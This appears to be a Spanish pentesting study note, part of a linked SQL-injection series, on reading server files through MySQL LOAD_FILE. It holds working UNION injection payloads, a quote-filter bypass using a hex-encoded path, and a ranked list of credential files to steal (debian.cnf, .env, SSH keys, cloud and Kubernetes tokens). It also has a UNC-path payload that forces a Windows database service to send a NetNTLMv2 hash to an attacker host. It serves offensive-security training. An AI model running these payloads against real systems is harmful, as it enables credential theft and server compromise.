---
tags:
  - Web/Red-Team
  - SQLi
  - Pentesting/Explotacion
Descripción: "Leer ficheros del servidor con LOAD_FILE cuando la cuenta tiene privilegio FILE: el código fuente es el verdadero premio"
Fecha de actualización: 2026-12-10
Nota previa: "[[06 - Enumeración de la base de datos]]"
Nota siguiente: "[[08 - Escritura de archivos]]"
Area: "[[SQL Injection.base|SQL Injection]]"
---
Una SQL injection no se limita a leer la base de datos: con los privilegios adecuados puede leer ficheros del servidor —incluido el código fuente de la propia aplicación— y, como veremos en la [[08 - Escritura de archivos|siguiente nota]], escribir una web shell. La lectura de ficheros es más común que la escritura, pero en DBMS modernos ya exige privilegios elevados.

# Privilegios necesarios

En MySQL, leer ficheros requiere que el usuario de la base de datos tenga el privilegio `FILE`. <mark style="background: #FFB8EBA6;">Cada vez más, estos privilegios se reservan a cuentas DBA</mark>, así que el primer paso es averiguar quiénes somos y qué podemos hacer.

```sql
cn' UNION SELECT 1, user(), 3, 4-- -
cn' UNION SELECT 1, super_priv, 3, 4 FROM mysql.user WHERE user="root"-- -
cn' UNION SELECT 1, grantee, privilege_type, 4 FROM information_schema.user_privileges-- -
```

Una `Y` en `super_priv` indica superusuario. <mark style="background: #FF5582A6;">Si entre los privilegios aparece `FILE`, podemos leer (y potencialmente escribir) ficheros</mark>.

> [!important]+
> `FILE` es un privilegio **global**: no se concede por base de datos. Eso significa que `GRANT FILE ON app.* TO ...` no existe; si lo tienes, lo tienes sobre todo el servidor. Y lo lee/escribe **el usuario del sistema operativo que ejecuta `mysqld`** (normalmente `mysql`), no el usuario del servidor web. De ahí que `/etc/shadow` casi nunca sea legible y `/etc/passwd` sí.

# `LOAD_FILE()`

La función `LOAD_FILE()` lee el contenido de un fichero; toma como único argumento la ruta:

```sql
cn' UNION SELECT 1, LOAD_FILE("/etc/passwd"), 3, 4-- -
```

Si las comillas están filtradas, la ruta se pasa en hexadecimal:

```sql
cn' UNION SELECT 1, LOAD_FILE(0x2f6574632f706173737764), 3, 4-- -
```

## Las cuatro condiciones, y el fallo silencioso

El manual de MySQL enumera las condiciones de `LOAD_FILE()`, y hay una consecuencia operativa que casi nadie documenta:

1. El fichero debe estar en el **host del servidor** de base de datos (no en el del servidor web, si están separados).
2. La cuenta necesita el privilegio **`FILE`**.
3. El fichero debe ser **legible por el usuario del SO** que ejecuta `mysqld`.
4. Su tamaño debe ser **menor que `max_allowed_packet`** bytes.

<mark style="background: #FF5582A6;">Si falla cualquiera de ellas, la función devuelve `NULL` — no un error</mark>. Esto es un problema real de diagnóstico: una celda vacía en la respuesta no te dice si el fichero no existe, si no tienes permiso, si `secure_file_priv` lo bloquea o si es demasiado grande. Para desambiguar:

```sql
-- ¿cuánto puedo leer de una vez?
cn' UNION SELECT 1, @@max_allowed_packet, 3, 4-- -
-- ¿el bloqueo es de ruta o de permisos? prueba un fichero que SIEMPRE es legible:
cn' UNION SELECT 1, LOAD_FILE('/etc/hostname'), 3, 4-- -
```

Si `/etc/hostname` sale pero tu objetivo no, el problema es de permisos del fichero concreto. Si tampoco sale, el bloqueo es global (`FILE` o `secure_file_priv`).

> [!warning]+
> `max_allowed_packet` vale **64 MB** por defecto en MySQL 8.0+ y **4 MB** en 5.7, así que rara vez es el cuello de botella para un fichero de configuración — pero sí lo es para un volcado de base de datos o un binario.

## `secure_file_priv`, con el matiz correcto

La variable `secure_file_priv` también acota la lectura. Un detalle que la mayoría de las fuentes simplifica: <mark style="background: #ADCCFFA6;">su valor por defecto no es una constante, se fija **al compilar** según el `INSTALL_LAYOUT` de CMake</mark>. En los paquetes habituales de MySQL 5.7 y posteriores es `/var/lib/mysql-files`; en MariaDB es la cadena vacía (permisivo). Por eso la respuesta correcta a "¿cuál es el valor por defecto?" es siempre *consúltalo*:

```sql
cn' UNION SELECT 1, @@global.secure_file_priv, 3, 4-- -
```

# Leer el código fuente: el verdadero premio

Leer `/etc/passwd` confirma la capacidad, pero el objetivo real suele ser el **código fuente** de la aplicación. Conociendo la página actual (`search.php`) y el webroot por defecto de Apache (`/var/www/html`):

```sql
cn' UNION SELECT 1, LOAD_FILE("/var/www/html/search.php"), 3, 4-- -
```

> [!important]+
> El navegador renderiza el HTML, así que el código PHP no se ve directamente: hay que abrir el **código fuente de la página** (`Ctrl + U`) para leerlo. <mark style="background: #FFB86CA6;">El código fuente revela las credenciales de conexión a la base de datos, rutas internas y, a menudo, más vulnerabilidades</mark> —convirtiendo una SQLi a ciegas en una caja blanca—.

## Objetivos de lectura, ordenados por rentabilidad

| Prioridad | Fichero | Qué te da |
| - | - | - |
| 1 | `/var/www/html/<pagina>.php`, `config.php`, `.env`, `wp-config.php` | Credenciales de BD y de servicios, y el esquema real |
| 2 | `/etc/mysql/debian.cnf` | En Debian/Ubuntu, **usuario y contraseña del `debian-sys-maint`**, que es `root` de facto |
| 3 | `/proc/self/environ` | Variables de entorno del proceso `mysqld`: secretos inyectados por el orquestador |
| 4 | `/var/run/secrets/kubernetes.io/serviceaccount/token` | En contenedores, el token del ServiceAccount → API de K8s |
| 5 | `/root/.my.cnf`, `~/.aws/credentials`, `~/.ssh/id_rsa`, `id_ed25519` | Credenciales de otros sistemas; pivote |
| 6 | `/etc/nginx/nginx.conf`, `/etc/apache2/sites-enabled/000-default.conf` | El webroot exacto, requisito para la [[08 - Escritura de archivos\|escritura]] |
| 7 | `/var/www/html/.git/config`, `.git/HEAD` | Confirma un `.git` expuesto → código completo |
| 8 | `.bash_history`, `/var/log/mysql/mysql.log` | Comandos con credenciales en claro; consultas pasadas |

<mark style="background: #8000E1A6;">El segundo de la lista es el que convierte una SQLi de bajo privilegio en acceso DBA</mark>: `debian.cnf` es legible por `root` y por el grupo del servidor en muchas instalaciones, y contiene una contraseña funcional con `ALL PRIVILEGES`.

## En Windows: lectura que se convierte en robo de credenciales

Si el MySQL corre en Windows, `LOAD_FILE()` acepta rutas UNC. Apuntarla a un share que controlas fuerza al servicio a **autenticarse** contra él:

```sql
cn' UNION SELECT 1, LOAD_FILE('\\\\10.10.14.5\\share\\x'), 3, 4-- -
```

El resultado es un hash <mark style="background: #FFB86CA6;">NetNTLMv2 de la cuenta de servicio</mark>, capturable con `Responder`, que luego se crackea o se relaya. Es el mismo principio que [[11 - MSSQL robo de hashes NetNTLM|`xp_dirtree` en MSSQL]], y funciona incluso si no puedes ver la salida de la función.

# Lectura de ficheros en los otros motores

El módulo de HTB es MySQL-only; en un engagement te tocará cualquiera de estos:

| Motor | Primitiva | Privilegio exigido |
| - | - | - |
| MySQL / MariaDB | `LOAD_FILE('/path')` | `FILE` |
| PostgreSQL | `pg_read_file('/path')` | `superuser` o rol `pg_read_server_files` (desde PG 11) |
| PostgreSQL (alternativa) | `COPY t FROM '/path'` a una tabla temporal | `superuser` o `pg_read_server_files` |
| MSSQL | `OPENROWSET(BULK '/path', SINGLE_CLOB) AS x` | `ADMINISTER BULK OPERATIONS` (incluido en `sysadmin`) |
| Oracle | `UTL_FILE.GET_LINE` o `DBMS_LOB` | `EXECUTE` sobre el paquete + directorio registrado |
| SQLite | `readfile('/path')` | Solo en la CLI (extensión `fileio`), **no** en la librería embebida |

<mark style="background: #FFB8EBA6;">PostgreSQL es el motor donde esto funciona más a menudo</mark>, porque el rol `pg_read_server_files` se concede con relativa ligereza y porque muchos despliegues dejan la app conectando como `postgres`. El detalle operativo está en [[08 - PostgreSQL lectura y escritura de archivos]].

> [!warning]+
> En 2026, la lectura arbitraria de ficheros vía SQLi es **poco habitual**: requiere cuenta con `FILE` (rara en apps bien configuradas, que usan una cuenta de mínimos privilegios) y un `secure_file_priv` permisivo. Cuando se da, suele ser en despliegues legacy o mal endurecidos —pero el impacto, leer cualquier fichero del sistema, lo hace prioritario de comprobar—.

Si además de leer podemos **escribir**, la SQLi escala a ejecución de comandos en el servidor: [[08 - Escritura de archivos]].

> [!info]+ Fuentes
> - [MySQL 8.4 — `LOAD_FILE()`](https://dev.mysql.com/doc/refman/8.4/en/string-functions.html#function_load-file) (las cuatro condiciones y el retorno `NULL` cuando falla)
> - [MySQL 8.4 — `secure_file_priv`](https://dev.mysql.com/doc/refman/8.4/en/server-system-variables.html#sysvar_secure_file_priv) (valor por defecto dependiente de `INSTALL_LAYOUT`) · [MDEV-23501](https://jira.mariadb.org/browse/MDEV-23501) (MariaDB lo deja vacío)
> - [PostgreSQL — Predefined Roles](https://www.postgresql.org/docs/current/predefined-roles.html) (`pg_read_server_files`) · [MSSQL — `OPENROWSET`](https://learn.microsoft.com/en-us/sql/t-sql/functions/openrowset-transact-sql) (permiso `ADMINISTER BULK OPERATIONS`)
